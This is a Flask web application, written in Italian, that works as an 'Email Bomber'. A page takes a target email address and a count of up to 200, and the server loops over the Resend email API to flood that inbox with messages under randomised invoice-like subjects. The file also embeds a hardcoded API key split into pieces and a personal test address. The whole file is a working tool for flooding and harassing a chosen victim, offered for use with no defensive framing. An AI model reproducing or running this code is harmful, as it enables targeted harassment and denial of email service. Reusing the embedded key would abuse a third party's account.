from flask import Flask, jsonify, request
import requests
import os
import random

app = Flask(__name__)

RESEND_KEY = 're_' + 'A375LUtG_EnEZdWER3CwJ3faWfMW7ZzY7'
FROM_EMAIL = 'onboarding@resend.dev'

def send_email(to_email, subject, body):
    url = 'https://api.resend.com/emails'
    headers = {
        'Authorization': 'Bearer ' + RESEND_KEY,
        'Content-Type': 'application/json'
    }
    data = {
        'from': FROM_EMAIL,
        'to': [to_email],
        'subject': subject,
        'text': body
    }
    try:
        r = requests.post(url, json=data, headers=headers, timeout=10)
        return r.status_code == 200
    except Exception as e:
        print('Errore:', str(e))
        return False

@app.route('/')
def home():
    return '''<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Email Bomber</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,sans-serif;background:#0f0f23;color:#fff;display:flex;align-items:center;justify-content:center;min-height:100vh}
.box{background:#1a1a3e;border-radius:20px;padding:30px;width:90%;max-width:400px;text-align:center}
h1{font-size:28px;margin-bottom:5px}
.sub{color:#888;font-size:14px;margin-bottom:20px}
input,select{width:100%;padding:14px;border-radius:10px;border:2px solid #333;background:#0f0f23;color:#fff;font-size:16px;margin-bottom:12px;outline:none}
input:focus,select:focus{border-color:#e74c3c}
.btn{width:100%;padding:16px;border-radius:12px;border:none;font-size:18px;font-weight:bold;cursor:pointer;margin-bottom:10px}
.btn-red{background:#e74c3c;color:#fff}
.btn-green{background:#2ecc71;color:#fff}
.btn-gray{background:#333;color:#fff}
.status{margin-top:15px;padding:12px;border-radius:10px;font-size:14px;display:none}
.ok{background:#1a3a1a;color:#2ecc71;display:block}
.err{background:#3a1a1a;color:#e74c3c;display:block}
.loading{background:#1a1a3e;color:#f39c12;display:block}
.stats{margin-top:15px;font-size:13px;color:#888}
</style>
</head>
<body>
<div class="box">
<h1>💣 EMAIL BOMBER</h1>
<p class="sub">Satura la casella email</p>
<input type="email" id="email" placeholder="Email bersaglio">
<select id="count">
<option value="10">10 email</option>
<option value="50">50 email</option>
<option value="100" selected>100 email</option>
<option value="200">200 email</option>
</select>
<button class="btn btn-green" onclick="doTest()">✅ TEST</button>
<button class="btn btn-red" onclick="doBomb()">💣 BOMBARDA</button>
<div id="status" class="status"></div>
<div class="stats" id="stats"></div>
</div>
<script>
function setStatus(msg, type) {
    var el = document.getElementById('status');
    el.textContent = msg;
    el.className = 'status ' + type;
}

function doTest() {
    var email = document.getElementById('email').value;
    if (!email) { setStatus('Metti un email!', 'err'); return; }
    setStatus('Invio test...', 'loading');
    var xhr = new XMLHttpRequest();
    xhr.open('POST', '/send', true);
    xhr.setRequestHeader('Content-Type', 'application/json');
    xhr.onload = function() {
        if (xhr.status === 200) {
            setStatus('✅ TEST OK! Email inviata!', 'ok');
        } else {
            setStatus('❌ Errore: ' + xhr.responseText, 'err');
        }
    };
    xhr.onerror = function() {
        setStatus('❌ Errore di connessione', 'err');
    };
    xhr.send(JSON.stringify({to: email, count: 1}));
}

function doBomb() {
    var email = document.getElementById('email').value;
    var count = document.getElementById('count').value;
    if (!email) { setStatus('Metti un email!', 'err'); return; }
    setStatus('💣 Bom barda ' + count + ' email...', 'loading');
    var xhr = new XMLHttpRequest();
    xhr.open('POST', '/bomb', true);
    xhr.setRequestHeader('Content-Type', 'application/json');
    xhr.onload = function() {
        if (xhr.status === 200) {
            setStatus('✅ FATTO! ' + count + ' email inviate!', 'ok');
            document.getElementById('stats').textContent = 'Email: ' + email + ' | Inviati: ' + count;
        } else {
            setStatus('❌ Errore: ' + xhr.responseText, 'err');
        }
    };
    xhr.onerror = function() {
        setStatus('❌ Errore di connessione', 'err');
    };
    xhr.send(JSON.stringify({to: email, count: parseInt(count)}));
}
</script>
</body>
</html>'''

@app.route('/test')
def test():
    ok = send_email('jjbbbvc567@gmail.com', 'Test Bomber', 'Email Bomber funziona!')
    if ok:
        return jsonify({'ok': True, 'message': 'Email inviata!'})
    else:
        return jsonify({'ok': False, 'message': 'Errore invio'})

@app.route('/send', methods=['POST'])
def send():
    d = request.json
    to = d.get('to', '')
    count = d.get('count', 1)
    if not to:
        return jsonify({'ok': False, 'message': 'Email mancante'}), 400
    subjects = ['Fattura', 'Offerta', 'Ordine', 'Account', 'Conferma', 'Promo', 'Notifica', 'Avviso', 'Bonus', 'Report']
    sent = 0
    for i in range(count):
        subj = random.choice(subjects) + ' #' + str(random.randint(100, 9999))
        body = 'Messaggio numero ' + str(i + 1) + ' di ' + str(count)
        if send_email(to, subj, body):
            sent += 1
    return jsonify({'ok': True, 'sent': sent, 'total': count})

@app.route('/bomb', methods=['POST'])
def bomb():
    d = request.json
    to = d.get('to', '')
    count = d.get('count', 100)
    if not to:
        return jsonify({'ok': False, 'message': 'Email mancante'}), 400
    subjects = ['Fattura', 'Offerta', 'Ordine', 'Account', 'Conferma', 'Promo', 'Notifica', 'Avviso', 'Bonus', 'Report']
    sent = 0
    for i in range(count):
        subj = random.choice(subjects) + ' #' + str(random.randint(100, 9999))
        body = 'Messaggio numero ' + str(i + 1) + ' di ' + str(count)
        if send_email(to, subj, body):
            sent += 1
    return jsonify({'ok': True, 'sent': sent, 'total': count})

port = int(os.environ.get('PORT', 10000))
app.run(host='0.0.0.0', port=port)